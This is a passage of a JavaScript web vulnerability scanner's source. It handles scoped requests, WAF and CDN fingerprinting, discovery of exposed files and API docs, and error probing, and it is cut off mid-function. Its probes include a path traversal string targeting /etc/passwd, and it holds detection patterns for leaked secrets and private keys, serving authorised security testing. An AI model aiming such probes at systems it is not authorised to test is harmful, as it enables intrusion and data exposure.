import { spawn } from "node:child_process";
import crypto from "node:crypto";
import dns from "node:dns/promises";
import http from "node:http";
import net from "node:net";
import tls from "node:tls";
import { chromium } from "playwright";
import {
  buildPayloads,
  looksLikeCommand,
  looksLikeRedirect,
  looksLikeReflection,
  looksLikeSsti,
  looksLikeTraversal,
  looksLikeXxe,
  looksLikeNosql,
  looksLikeLdap,
  looksLikeJndi,
  looksLikeCrlf,
  looksLikeXpath,
  looksLikeXslt,
  looksLikeLfi,
  looksLikeDeserialization,
  looksLikeLatex,
  looksLikeGraphql,
  looksLikePromptInjection,
  looksLikeLogInjection,
  isUrlLike,
  isFileLike,
  isCommandLike,
} from "./payloads.mjs";

const MAX_BODY = 512 * 1024;
const MAX_EVIDENCE = 3000;
const DEFAULT_TIMEOUT = 12000;
const DEFAULT_BUDGET = 300;
const BLOCKED_HOSTS = new Set(["169.254.169.254", "metadata.google.internal", "metadata", "instance-data", "100.100.100.200", "0.0.0.0", "::"]);

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function truncate(value, max = MAX_EVIDENCE) {
  const text = String(value ?? "");
  return text.length > max ? `${text.slice(0, max)}\n[truncated]` : text;
}

function redact(value) {
  return String(value ?? "")
    .replace(/(authorization|cookie|set-cookie|password|passwd|pwd|token|secret|api[_-]?key|session)\s*[:=]\s*[^\s,;]+/gi, "$1=<redacted>")
    .replace(/(Bearer|Basic)\s+[A-Za-z0-9._~+/=-]{8,}/g, "$1 <redacted>");
}

function finding(key, title, severity, impact, recommendation, evidence, options = {}) {
  return {
    key,
    title,
    severity,
    category: options.category || "security",
    impact,
    recommendation,
    evidence: Array.isArray(evidence) ? evidence : (evidence ? [evidence] : []),
    wstg: options.wstg || [],
    owasp: options.owasp || [],
    cwe: options.cwe || [],
    confidence: options.confidence || "medium",
    status: options.status || "confirmed",
    proof_of_concept: options.proof_of_concept || null,
  };
}

function completionStatus(findings, clean = "not_reproduced") {
  return Array.isArray(findings) && findings.length ? "confirmed" : clean;
}

function describeFetchError(error, url) {
  const code = error?.cause?.code || error?.code || "";
  const detail = String(error?.cause?.message || error?.message || error)
    .split(/\s+Call log:/i)[0]
    .replace(/\s+/g, " ")
    .trim()
    .slice(0, 180);
  let host = "";
  try { host = new URL(url).hostname; } catch { /* ignore */ }
  const connectionFailure = ["ECONNREFUSED", "ENOTFOUND", "EHOSTUNREACH", "ENETUNREACH", "ETIMEDOUT"].includes(code)
    || /ECONNREFUSED|ERR_CONNECTION_REFUSED|ERR_NAME_NOT_RESOLVED|ENOTFOUND|EHOSTUNREACH|ENETUNREACH|ETIMEDOUT/i.test(detail);
  if (connectionFailure) {
    if (["127.0.0.1", "localhost", "::1", "[::1]"].includes(host)) {
      return `Target unreachable from the web runner (${code || "connection refused"}). Use http://web or host.docker.internal instead of 127.0.0.1.`;
    }
    return `Target unreachable from the web runner (${code || "connection failed"}).`;
  }
  if (code === "DEPTH_ZERO_SELF_SIGNED_CERT" || /self[- ]signed|ERR_CERT_AUTHORITY_INVALID|ERR_CERT/i.test(detail)) {
    return "TLS certificate is not trusted by the web runner.";
  }
  return `Request failed${code ? ` (${code})` : ""}: ${detail}`;
}

function evidence(url, request, response, claim) {
  return {
    path: url,
    line_start: 1,
    line_end: 1,
    excerpt: truncate(`${request ? `${request}\n\n` : ""}${response || ""}`),
    claim: claim || "Observed during web application testing.",
    runtime: true,
  };
}

function isPrivateAddress(address) {
  if (net.isIPv4(address)) {
    const [a, b] = address.split(".").map(Number);
    if (a === 10 || a === 127 || a === 0) return true;
    if (a === 169 && b === 254) return true;
    if (a === 172 && b >= 16 && b <= 31) return true;
    if (a === 192 && b === 168) return true;
    if (a === 100 && b >= 64 && b <= 127) return true;
    if (a === 198 && (b === 18 || b === 19)) return true;
    if (a >= 224) return true;
    return false;
  }
  if (net.isIPv6(address)) {
    const value = address.toLowerCase();
    if (value === "::1" || value === "::") return true;
    if (value.startsWith("fc") || value.startsWith("fd")) return true;
    if (/^fe[89ab]/.test(value)) return true;
    if (value.startsWith("::ffff:")) return isPrivateAddress(value.slice(7));
    return false;
  }
  return false;
}

async function hostAllowed(url, target, allowedHosts) {
  const targetHost = new URL(target).hostname.toLowerCase();
  const host = url.hostname.toLowerCase();
  if (BLOCKED_HOSTS.has(host)) return false;
  const allowed = allowedHosts.map((item) => String(item || "").toLowerCase());
  const explicitlyAllowed = allowed.includes(host);
  if (host !== targetHost && !explicitlyAllowed) return false;
  // Resolve the name before connecting. Private, loopback, link-local, and
  // metadata addresses are allowed only when the operator explicitly listed
  // the host in WEB_SCAN_ALLOWED_HOSTS; a client-supplied target alone is
  // not enough to reach an internal service.
  let addresses;
  try {
    addresses = await dns.lookup(host.replace(/^\[/, "").replace(/\]$/, ""), { all: true, verbatim: true });
  } catch {
    return false;
  }
  if (!addresses.length) return false;
  if (addresses.some((entry) => isPrivateAddress(entry.address)) && !explicitlyAllowed) return false;
  return true;
}

async function makeUrl(raw, target, allowedHosts) {
  let url;
  try {
    url = new URL(raw, target);
  } catch {
    return null;
  }
  if (!["http:", "https:"].includes(url.protocol)) return null;
  if (!(await hostAllowed(url, target, allowedHosts))) return null;
  return url;
}

function cookieHeader(jar, url) {
  const store = jar.get(url.hostname);
  if (!store || !store.size) return "";
  return [...store.entries()].map(([name, value]) => `${name}=${value}`).join("; ");
}

function storeCookies(jar, url, headers) {
  const raw = typeof headers.getSetCookie === "function" ? headers.getSetCookie() : [headers.get("set-cookie")].filter(Boolean);
  if (!raw.length) return;
  const store = jar.get(url.hostname) || new Map();
  for (const line of raw) {
    const first = String(line).split(";")[0];
    const eq = first.indexOf("=");
    if (eq <= 0) continue;
    store.set(first.slice(0, eq).trim(), first.slice(eq + 1).trim());
  }
  jar.set(url.hostname, store);
}

async function request(url, {
  method = "GET",
  headers = {},
  body = null,
  jar,
  target,
  allowedHosts = [],
  timeoutMs = DEFAULT_TIMEOUT,
  follow = 3,
  signal = null,
  budget = null,
  authHeaders = null,
} = {}) {
  if (budget) {
    if (budget.used >= budget.max) {
      const error = new Error("Web scan request budget exhausted.");
      error.code = "BUDGET";
      throw error;
    }
    budget.used += 1;
  }
  let current = await makeUrl(url, target, allowedHosts);
  if (!current) throw new Error("Request is outside the approved target scope.");
  let currentMethod = method;
  let currentBody = body;
  const redirects = [];
  for (let attempt = 0; attempt <= follow; attempt += 1) {
    const requestHeaders = { ...headers, ...(authHeaders || {}) };
    const cookie = cookieHeader(jar, current);
    if (cookie && !Object.keys(requestHeaders).some((name) => name.toLowerCase() === "cookie")) requestHeaders.Cookie = cookie;
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs);
    const requestSignal = signal ? AbortSignal.any([controller.signal, signal]) : controller.signal;
    let response;
    try {
      response = await fetch(current, {
        method: currentMethod,
        headers: requestHeaders,
        body: ["GET", "HEAD"].includes(currentMethod) ? undefined : currentBody,
        redirect: "manual",
        signal: requestSignal,
      });
    } catch (error) {
      throw new Error(describeFetchError(error, current.href));
    } finally {
      clearTimeout(timer);
    }
    storeCookies(jar, current, response.headers);
    const location = response.headers.get("location");
    if (follow > 0 && location && [301, 302, 303, 307, 308].includes(response.status) && attempt < follow) {
      const next = await makeUrl(location, current.href, allowedHosts);
      if (!next) {
        redirects.push({ from: current.href, to: location, status: response.status, followed: false, reason: "outside scope" });
        return { response, url: current, redirects, body: "" };
      }
      redirects.push({ from: current.href, to: next.href, status: response.status, followed: true });
      current = next;
      if (response.status === 303 || ((response.status === 301 || response.status === 302) && currentMethod !== "GET" && currentMethod !== "HEAD")) {
        currentMethod = "GET";
        currentBody = null;
      }
      continue;
    }
    const buffer = Buffer.from(await response.arrayBuffer());
    return { response, url: current, redirects, body: buffer.subarray(0, MAX_BODY).toString("utf8") };
  }
  throw new Error("Too many redirects.");
}

async function fetchText(url, options = {}) {
  const result = await request(url, options);
  return result;
}

function headerMap(headers) {
  const out = {};
  for (const [name, value] of headers.entries()) out[name.toLowerCase()] = value;
  return out;
}

function htmlTitle(html) {
  return String(html || "").match(/<title[^>]*>([\s\S]*?)<\/title>/i)?.[1]?.trim() || null;
}

function bodyHash(body) {
  return crypto.createHash("sha256").update(String(body || "")).digest("hex");
}

async function baselineFor(ctx) {
  if (ctx.baseline !== undefined) return ctx.baseline;
  try {
    const page = await fetchText(ctx.target.href, { ...ctx, follow: 0 });
    ctx.baseline = {
      status: page.response.status,
      contentType: (page.response.headers.get("content-type") || "").toLowerCase(),
      length: page.body.length,
      hash: bodyHash(page.body),
      title: htmlTitle(page.body),
    };
  } catch {
    ctx.baseline = null;
  }
  return ctx.baseline;
}

function isSpaFallback(result, baseline) {
  if (!baseline) return false;
  const status = result.response.status;
  const type = (result.response.headers.get("content-type") || "").toLowerCase();
  if (status !== 200 || !type.includes("text/html")) return false;
  if (bodyHash(result.body) === baseline.hash) return true;
  const title = htmlTitle(result.body);
  return Boolean(baseline.title && title === baseline.title && /<app-root|<div id="root"|<div id="app"/i.test(result.body));
}

// ---------------------------------------------------------------------------
// Application defense fingerprints
//
// @helio-scan-defense-catalog — this block names products for detection, so the
// static defense inventory must not treat these literals as deployment evidence.
//
// A WAF, CDN, or bot-management layer is not a vulnerability. It is an
// environmental control that changes how the rest of the scan should be
// interpreted: a blocked probe is "not reproduced because of a defense",
// not "the application is safe". These signatures are deliberately
// conservative and only report products with distinctive headers/cookies.
// ---------------------------------------------------------------------------

const WAF_HEADER_SIGNATURES = [
  ["cf-ray", "Cloudflare"],
  ["cf-mitigated", "Cloudflare"],
  ["x-akamai-transformed", "Akamai"],
  ["akamai-grn", "Akamai"],
  ["x-amzn-waf-action", "AWS WAF"],
  ["x-sucuri-id", "Sucuri"],
  ["x-sucuri-cache", "Sucuri"],
  ["x-datadome", "DataDome"],
  ["x-iinfo", "Imperva"],
  ["x-mod-security", "ModSecurity"],
  ["server", "server"],
];

const CDN_HEADER_SIGNATURES = [
  ["cf-cache-status", "Cloudflare"],
  ["x-amz-cf-id", "Amazon CloudFront"],
  ["x-amz-cf-pop", "Amazon CloudFront"],
  ["x-azure-ref", "Azure Front Door"],
  ["x-fastly-request-id", "Fastly"],
  ["x-served-by", "Fastly"],
  ["x-varnish", "Varnish"],
  ["x-cache", "CDN cache"],
  ["x-cdn", "CDN"],
  ["x-edge-", "CDN edge"],
  ["x-proxy-cache", "proxy cache"],
];

const WAF_COOKIE_SIGNATURES = [
  [/^(?:__cf_bm|cf_clearance|__cfduid)$/i, "Cloudflare"],
  [/^(?:_abck|ak_bmsc|bm_sz|bm_sv)$/i, "Akamai Bot Manager"],
  [/^(?:incap_ses_|visid_incap)/i, "Imperva"],
  [/^datadome$/i, "DataDome"],
  [/^aws-waf-token$/i, "AWS WAF"],
  [/^(?:TS01|TS[0-9a-f]{8})$/i, "F5 BIG-IP"],
  [/^citrix_ns_id$/i, "Citrix NetScaler"],
];

const BLOCK_PAGE_PATTERNS = [
  /just a moment/i,
  /attention required! \| cloudflare/i,
  /checking your browser/i,
  /access denied/i,
  /request blocked/i,
  /web application firewall/i,
  /the requested url was rejected/i,
  /support id/i,
  /incident id/i,
  /captcha/i,
  /bot detection/i,
  /security checkpoint/i,
  /akamai reference/i,
];

export function fingerprintDefenses(headers = {}, cookieHeaders = []) {
  const lower = {};
  for (const [name, value] of Object.entries(headers || {})) {
    lower[String(name).toLowerCase()] = Array.isArray(value) ? value.join(", ") : String(value ?? "");
  }
  const waf = new Set();
  const cdn = new Set();
  for (const [name, label] of WAF_HEADER_SIGNATURES) {
    if (!lower[name]) continue;
    if (name === "server") {
      const value = lower.server.toLowerCase();
      const product = /cloudflare/.test(value) ? "Cloudflare"
        : /akamaighost|akamai/.test(value) ? "Akamai"
        : /sucuri/.test(value) ? "Sucuri"
        : /barracuda/.test(value) ? "Barracuda"
        : /big-?ip|f5/.test(value) ? "F5 BIG-IP"
        : /mod_security|modsecurity/.test(value) ? "ModSecurity"
        : null;
      if (product) waf.add(product);
      continue;
    }
    waf.add(label);
  }
  for (const [name, label] of CDN_HEADER_SIGNATURES) {
    if (lower[name]) cdn.add(label);
  }
  const cookieMatches = [];
  for (const raw of Array.isArray(cookieHeaders) ? cookieHeaders : []) {
    const name = String(raw).split("=")[0].trim();
    for (const [pattern, label] of WAF_COOKIE_SIGNATURES) {
      if (pattern.test(name)) {
        waf.add(label);
        cookieMatches.push({ name, product: label });
      }
    }
  }
  const interestingHeaders = {};
  for (const name of [
    "server", "via", "x-powered-by", "x-cache", "cf-cache-status", "cf-ray",
    "x-amz-cf-pop", "x-azure-ref", "x-fastly-request-id", "x-served-by",
    "x-varnish", "x-akamai-transformed", "akamai-grn", "x-sucuri-id",
    "x-datadome", "x-iinfo", "x-amzn-waf-action",
  ]) {
    if (lower[name]) interestingHeaders[name] = truncate(lower[name], 160);
  }
  return {
    waf: [...waf].sort(),
    cdn: [...cdn].sort(),
    server: lower.server || null,
    headers: interestingHeaders,
    cookies: cookieMatches,
    rate_limit_headers: Object.fromEntries(Object.entries(lower).filter(([name]) => (
      /^(?:x-)?rate-?limit|^retry-after$|^x-ratelimit|^ratelimit/i.test(name)
    ))),
  };
}

export function defenseBlockSignal(status, body, headers = {}) {
  const text = String(body || "");
  const mitigated = String(headers["cf-mitigated"] || "").toLowerCase();
  if (mitigated) return `Cloudflare ${mitigated} challenge`;
  if (status === 429) return "HTTP 429 rate limit or bot challenge";
  if ([403, 406, 451, 503].includes(status)) {
    const pattern = BLOCK_PAGE_PATTERNS.find((item) => item.test(text));
    if (pattern) return `HTTP ${status}: ${pattern.source}`;
  }
  if (status >= 400 && BLOCK_PAGE_PATTERNS.some((item) => item.test(text))) {
    return `HTTP ${status}: defense block page`;
  }
  return null;
}

function looksLikeApiDoc(path, result) {
  const body = String(result.body || "");
  const type = (result.response.headers.get("content-type") || "").toLowerCase();
  if (path === "/graphql") return /"__schema"\s*:|"data"\s*:\s*\{[^}]*"__schema"/i.test(body) && !/<app-root/i.test(body);
  if (/swagger-ui|Swagger UI/i.test(body)) return true;
  if (type.includes("application/json")) {
    return /"(openapi|swagger|paths|components|info)"\s*:/.test(body);
  }
  return false;
}

function looksLikeExposedFile(path, result) {
  const body = String(result.body || "");
  const type = (result.response.headers.get("content-type") || "").toLowerCase();
  if (/^\/(package\.json|package-lock\.json|yarn\.lock)$/i.test(path)) {
    if (path.endsWith("yarn.lock")) return /^# yarn lockfile|^# THIS IS AN AUTOGENERATED FILE/m.test(body);
    try { JSON.parse(body); return true; } catch { return false; }
  }
  if (/^\.env(\.|$)/i.test(path)) return /^[A-Za-z_][A-Za-z0-9_]*\s*=/m.test(body);
  if (/^\.git\//i.test(path)) return /\[core\]|^ref:/im.test(body);
  if (/^\.svn\//i.test(path)) return /^\d+$|^<\?xml|dir\b/im.test(body);
  if (/^\.htaccess$|^\.htpasswd$|^web\.config$/i.test(path)) return /^\s*(<|Rewrite|Auth|Directory|Deny|Allow|Require)/im.test(body);
  if (/^config\.php$/i.test(path)) return /<\?php/i.test(body);
  if (/^Dockerfile$/i.test(path)) return /^\s*FROM\s+/im.test(body);
  if (/^docker-compose\.ya?ml$/i.test(path)) return /^\s*services\s*:/im.test(body);
  if (/\.(zip|tar\.gz|tgz)$/i.test(path)) return /zip|gzip|octet-stream/i.test(type) || body.startsWith("PK") || body.charCodeAt(0) === 0x1f;
  if (/\.(sqlite|db)$/i.test(path)) return /SQLite format 3/i.test(body) || /sqlite/i.test(type);
  if (/^(swagger|openapi)\.json$|^v3\/api-docs$/i.test(path)) return /"(openapi|swagger|paths)"\s*:/.test(body);
  if (/api-docs|swagger-ui/i.test(path)) return /swagger-ui|Swagger UI/i.test(body) && !/<app-root/i.test(body);
  if (/graphql|graphiql/i.test(path)) return /"__schema"\s*:/i.test(body) && !/<app-root/i.test(body);
  if (/metrics$/i.test(path)) return /^# HELP\s|^# TYPE\s/im.test(body) && !/<app-root/i.test(body);
  if (/server-status|server-info|actuator|healthz?|readyz/i.test(path)) return !/<app-root/i.test(body) && /"status"|"health"|actuator|Server Status|Server Information/i.test(body);
  if (/^\/ftp(\/|$)/i.test(path)) return /listing directory|Index of|directory listing|href=["'][^"']+["']/i.test(body) && !/<app-root/i.test(body);
  if (/id_rsa|id_dsa/i.test(path)) return /BEGIN (RSA |DSA |OPENSSH )?PRIVATE KEY/i.test(body);
  if (/credentials|secrets/i.test(path)) return /^[A-Za-z_][A-Za-z0-9_]*\s*[=:]\s*\S+/m.test(body) || /^\s*[\[{]/m.test(body);
  return !/<app-root/i.test(body);
}

function jsonLooksSensitive(body) {
  return /"(password|passwd|pwd|token|access_token|refresh_token|secret|api[_-]?key|role|admin|email|address|card)"\s*:/i.test(String(body || ""));
}

function jwtAuthUserId(ctx) {
  const token = ctx.authToken
    || String(ctx.authHeaders?.Authorization || "").replace(/^Bearer\s+/i, "");
  const info = jwtInfo(token);
  if (!info) return null;
  const id = info.payload?.data?.id ?? info.payload?.id ?? info.payload?.sub ?? null;
  return id == null ? null : String(id);
}

function htmlLinks(html, base) {
  const links = [];
  const regex = /<a\b[^>]*href=["']([^"']+)["'][^>]*>/gi;
  let match;
  while ((match = regex.exec(String(html || "")))) {
    try {
      const url = new URL(match[1], base);
      if (["http:", "https:"].includes(url.protocol)) links.push(url.href);
    } catch { /* ignore */ }
  }
  return [...new Set(links)].slice(0, 100);
}

function htmlScripts(html, base) {
  const scripts = [];
  const regex = /<script\b[^>]*src=["']([^"']+)["'][^>]*>/gi;
  let match;
  while ((match = regex.exec(String(html || "")))) {
    try {
      scripts.push({ src: new URL(match[1], base).href, tag: match[0] });
    } catch { /* ignore */ }
  }
  return scripts.slice(0, 50);
}

function htmlForms(html, base) {
  const forms = [];
  const regex = /<form\b([^>]*)>([\s\S]*?)<\/form>/gi;
  let match;
  while ((match = regex.exec(String(html || "")))) {
    const attrs = match[1] || "";
    const body = match[2] || "";
    const action = /action=["']([^"']*)["']/i.exec(attrs)?.[1] || "";
    const method = (/method=["']([^"']*)["']/i.exec(attrs)?.[1] || "GET").toUpperCase();
    const fields = [];
    const fieldRegex = /<(input|textarea|select)\b([^>]*)>/gi;
    let field;
    while ((field = fieldRegex.exec(body))) {
      const name = /name=["']([^"']*)["']/i.exec(field[2])?.[1];
      if (!name) continue;
      const type = (/type=["']([^"']*)["']/i.exec(field[2])?.[1] || "text").toLowerCase();
      const value = /value=["']([^"']*)["']/i.exec(field[2])?.[1] || "";
      const checked = /\bchecked\b/i.test(field[2]);
      fields.push({ name, type, value, checked });
    }
    try {
      forms.push({ action: new URL(action || base, base).href, method, fields });
    } catch { /* ignore */ }
  }
  return forms.slice(0, 20);
}

function htmlComments(html) {
  return [...String(html || "").matchAll(/<!--([\s\S]*?)-->/g)].map((match) => match[1].trim()).filter(Boolean).slice(0, 30);
}

function looksLikeSqlError(text) {
  return /(SQL syntax|mysql_fetch|mysqli_|PostgreSQL|pg_query|SQLite|sqlite3|ORA-\d+|Unclosed quotation|quoted string not properly terminated|syntax error at or near)/i.test(String(text || ""));
}

function looksLikeSecret(text) {
  return /(password|passwd|pwd|secret|api[_-]?key|access[_-]?token|refresh[_-]?token|authorization|bearer\s+[A-Za-z0-9._~+/=-]{12,})/i.test(String(text || ""));
}

function base64UrlDecode(value) {
  try {
    return Buffer.from(String(value).replace(/-/g, "+").replace(/_/g, "/"), "base64").toString("utf8");
  } catch {
    return "";
  }
}

function jwtInfo(value) {
  const parts = String(value || "").split(".");
  if (parts.length !== 3) return null;
  try {
    const header = JSON.parse(base64UrlDecode(parts[0]));
    const payload = JSON.parse(base64UrlDecode(parts[1]));
    return { header, payload };
  } catch {
    return null;
  }
}

async function startCallback() {
  const requests = [];
  const server = http.createServer((req, res) => {
    requests.push({ url: req.url, method: req.method, headers: req.headers, at: Date.now() });
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end("helio-scan-ssrf");
  });
  await new Promise((resolve) => server.listen(0, "0.0.0.0", resolve));
  const address = server.address();
  const host = Object.values((await import("node:os")).networkInterfaces()).flat().find((item) => item && item.family === "IPv4" && !item.internal)?.address;
  return { server, requests, port: address.port, host: host || "127.0.0.1" };
}

function closeServer(server) {
  return new Promise((resolve) => {
    try { server.close(() => resolve()); } catch { resolve(); }
  });
}

function runTool(command, args, { timeoutMs = 120000 } = {}) {
  return new Promise((resolve) => {
    const child = spawn(command, args, { stdio: ["ignore", "pipe", "pipe"] });
    const stdout = [];
    const stderr = [];
    let size = 0;
    let timedOut = false;
    const timer = setTimeout(() => {
      timedOut = true;
      try { child.kill("SIGKILL"); } catch { /* ignore */ }
    }, timeoutMs);
    const collect = (chunks, chunk) => {
      if (size >= 16 * 1024 * 1024) return;
      chunks.push(chunk);
      size += chunk.length;
    };
    child.stdout.on("data", (chunk) => collect(stdout, chunk));
    child.stderr.on("data", (chunk) => collect(stderr, chunk));
    child.on("error", (error) => {
      clearTimeout(timer);
      resolve({ ok: false, stdout: "", stderr: String(error?.message || error), code: error?.code || -1 });
    });
    child.on("close", (code, signal) => {
      clearTimeout(timer);
      resolve({
        ok: code === 0 && !timedOut,
        stdout: Buffer.concat(stdout).toString("utf8"),
        stderr: Buffer.concat(stderr).toString("utf8"),
        code: code ?? -1,
        signal,
        timedOut,
      });
    });
  });
}

function hashParams(link) {
  try {
    const url = new URL(link);
    const hash = url.hash.replace(/^#/, "");
    const query = hash.includes("?") ? hash.slice(hash.indexOf("?") + 1) : "";
    return query ? [...new URLSearchParams(query).keys()] : [];
  } catch {
    return [];
  }
}

async function collectTargets(ctx, { pageLimit = 30, linkLimit = 100 } = {}) {
  const target = ctx.target;
  const root = await fetchText(target.href, ctx);
  const links = htmlLinks(root.body, target.href)
    .filter((link) => {
      try {
        if (new URL(link).origin !== target.origin) return false;
        // Never crawl session-destroying or setup endpoints; fetching logout.php
        // during discovery would end the authenticated scan.
        return !/\/(?:logout|login|setup|security)\.php(?:[?#]|$)/i.test(link);
      } catch { return false; }
    })
    .slice(0, linkLimit);
  const forms = htmlForms(root.body, target.href);
  const pages = [];
  for (const link of links.slice(0, pageLimit)) {
    try {
      const result = await fetchText(link, { ...ctx, follow: 1 });
      pages.push({ url: link, body: result.body });
      forms.push(...htmlForms(result.body, link));
    } catch { /* ignore */ }
  }
  const params = new Set();
  const queryPoints = new Map();
  for (const html of [root.body, ...pages.map((page) => page.body)]) {
    for (const link of htmlLinks(html, target.href)) {
      try {
        const url = new URL(link);
        for (const key of url.searchParams.keys()) {
          params.add(key);
          queryPoints.set(`${url.origin}${url.pathname}|${key}`, { url: `${url.origin}${url.pathname}${url.search}`, name: key });
        }
      } catch { /* ignore */ }
      for (const key of hashParams(link)) params.add(key);
    }
  }
  return { root, links, forms, params: [...params], queryPoints: [...queryPoints.values()] };
}

function extractJsonObject(text, key) {
  const marker = `"${key}"`;
  const start = text.indexOf(marker);
  if (start < 0) return null;
  const colon = text.indexOf(":", start + marker.length);
  if (colon < 0) return null;
  let index = colon + 1;
  while (index < text.length && /\s/.test(text[index])) index += 1;
  if (text[index] !== "{") return null;
  const begin = index;
  let depth = 0;
  let inString = false;
  let escaped = false;
  for (; index < text.length; index += 1) {
    const char = text[index];
    if (inString) {
      if (escaped) escaped = false;
      else if (char === "\\") escaped = true;
      else if (char === '"') inString = false;
      continue;
    }
    if (char === '"') { inString = true; continue; }
    if (char === "{") depth += 1;
    else if (char === "}") {
      depth -= 1;
      if (depth === 0) { index += 1; break; }
    }
  }
  try { return JSON.parse(text.slice(begin, index)); } catch { return null; }
}

function openApiPathsFromDocument(json) {
  const paths = [];
  let prefix = "";
  try {
    const server = Array.isArray(json.servers) && json.servers[0]?.url ? String(json.servers[0].url) : "";
    if (server) prefix = new URL(server, "http://placeholder").pathname.replace(/\/$/, "");
  } catch { prefix = ""; }
  for (const path of Object.keys(json.paths || {})) {
    if (!String(path).startsWith("/")) continue;
    paths.push(`${prefix}${path}`.replace(/\{([^}]+)\}/g, "1"));
  }
  return paths;
}

async function discoverOpenApiPaths(ctx, limit = 30) {
  const found = [];
  const candidates = ["/openapi.json", "/swagger.json", "/v3/api-docs", "/api-docs/swagger.json", "/api-docs/openapi.json", "/swagger/v1/swagger.json"];
  for (const doc of candidates) {
    try {
      const result = await request(new URL(doc, ctx.target.origin).href, { ...ctx, follow: 3 });
      if (result.response.status !== 200) continue;
      const json = JSON.parse(result.body);
      found.push(...openApiPathsFromDocument(json));
      if (found.length) break;
    } catch { /* not a JSON OpenAPI document */ }
  }
  if (!found.length) {
    // Swagger UI commonly embeds the specification in swagger-ui-init.js.
    for (const init of ["/api-docs/swagger-ui-init.js", "/swagger-ui-init.js", "/swagger/swagger-ui-init.js"]) {
      try {
        const result = await request(new URL(init, ctx.target.origin).href, { ...ctx, follow: 3 });
        if (result.response.status !== 200) continue;
        const json = extractJsonObject(String(result.body || ""), "swaggerDoc");
        if (!json) continue;
        found.push(...openApiPathsFromDocument(json));
        if (found.length) break;
      } catch { /* not a Swagger UI init script */ }
    }
  }
  return [...new Set(found)].slice(0, limit);
}

async function runInfo(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const page = await fetchText(target.href, ctx);
  const headers = headerMap(page.response.headers);
  const title = htmlTitle(page.body);
  const baseline = { hash: bodyHash(page.body), title };
  const links = htmlLinks(page.body, target.href);
  const scripts = htmlScripts(page.body, target.href);
  const forms = htmlForms(page.body, target.href);
  const comments = htmlComments(page.body);
  const sameOriginLinks = links.filter((link) => {
    try { return new URL(link).origin === target.origin; } catch { return false; }
  });
  observations.push({ type: "info.page", status: page.response.status, title, server: headers.server || null, powered_by: headers["x-powered-by"] || null, links: links.length, scripts: scripts.length, forms: forms.length });
  observations.push({
    type: "request_map",
    urls: [...new Set([target.href, ...sameOriginLinks])].slice(0, 200),
    forms: forms.slice(0, 50),
    response_headers: headers,
  });
  if (headers.server || headers["x-powered-by"]) {
    findings.push(finding("web.info.banner", "Server or framework banner disclosed", "low", `The response discloses ${headers.server ? `server ${headers.server}` : ""}${headers.server && headers["x-powered-by"] ? " and " : ""}${headers["x-powered-by"] ? `framework ${headers["x-powered-by"]}` : ""}. Banner disclosure helps attackers select targeted exploits.`, "Remove or minimize Server and X-Powered-By headers.", evidence(target.href, `GET ${target.pathname || "/"}`, `Server: ${headers.server || "—"}\nX-Powered-By: ${headers["x-powered-by"] || "—"}`, "Response banners were disclosed."), { wstg: ["WSTG-INFO-02"], owasp: ["A05"], cwe: ["CWE-200"], confidence: "high" }));
  }
  const sourceMap = String(page.body).match(/sourceMappingURL=([^\s*]+)/i)?.[1];
  if (sourceMap) {
    findings.push(finding("web.info.sourcemap", "JavaScript source map is exposed", "medium", "A source map reference is present in a production script. Source maps can reveal original source code, internal paths, and comments.", "Disable source maps in production or restrict access to them.", evidence(target.href, `GET ${target.pathname || "/"}`, `sourceMappingURL=${sourceMap}`, "Source map reference found in HTML."), { wstg: ["WSTG-INFO-05"], owasp: ["A05"], cwe: ["CWE-540"], confidence: "high" }));
  }
  const sensitiveComments = comments.filter((comment) => looksLikeSecret(comment) || /TODO|FIXME|internal|admin|debug/i.test(comment));
  if (sensitiveComments.length) {
    findings.push(finding("web.info.comments", "Sensitive HTML comments are exposed", "low", "HTML comments contain internal notes, credentials, or debugging hints.", "Remove developer comments from production HTML.", evidence(target.href, `GET ${target.pathname || "/"}`, sensitiveComments.slice(0, 3).join("\n"), "Sensitive comments were found."), { wstg: ["WSTG-INFO-05"], owasp: ["A05"], cwe: ["CWE-200"], confidence: "medium" }));
  }
  for (const path of ["/robots.txt", "/sitemap.xml", "/.well-known/security.txt", "/security.txt"]) {
    try {
      const result = await fetchText(new URL(path, target.origin).href, { ...ctx, follow: 0 });
      if (result.response.status === 200 && result.body.trim() && !isSpaFallback(result, baseline)) {
        observations.push({ type: "info.file", path, status: 200, excerpt: truncate(result.body, 500) });
      }
    } catch { /* ignore */ }
  }
  return {
    status: "completed",
    reason: `Information gathering completed for ${target.href}: ${observations.length} observation${observations.length === 1 ? "" : "s"} recorded (${links.length} links, ${scripts.length} scripts, ${forms.length} forms). Information gathering is not a vulnerability class, so it is not marked reproduced or not reproduced.`,
    observations,
    findings,
  };
}

async function runError(ctx) {
  const observations = [];
  const findings = [];
  const target = ctx.target;
  const probes = [
    { path: `/helio-scan-missing-${crypto.randomBytes(3).toString("hex")}`, label: "missing route" },
    { path: "/?id=%", label: "malformed percent" },
    { path: "/?id='", label: "single quote" },
    { path: "/?id=[", label: "unclosed bracket" },
    { path: "/?id={\"a\":1}", label: "JSON fragment" },
    { path: "/?id=../../../../etc/passwd", label: "traversal string" },
  ];
  const stackPattern = /(Traceback \(most recent call last\)|at [\w.$]+ \(.*:\d+:\d+\)|java\.lang\.[A-Za-z]+Exception|System\.[A-Za-z]+Exception|Fatal error:|Uncaught (?:Error|Exception)|Stack trace:|NullReferenceException|Whoops|SQLSTATE|SQL syntax|ORA-\d{5}|Microsoft OLE DB)/i;
  const debugPattern = /(DEBUG\s*=\s*True|debug mode|werkzeug|django\.core\.exceptions|express\/lib\/router|X-Debug-Token|phpinfo\(\))/i;
  for (const probe of probes) {
    try {
      const result = await request(new URL(probe.path, target.origin).href, { ...ctx, follow: 0 });
      const body = String(result.body || "");
      const matched = body.match(stackPattern)?.[0] || null;
      if (matched) {
        observations.push({ type: "error.verbose", probe: probe.label, status: result.response.status, match: matched.slice(0, 120) });
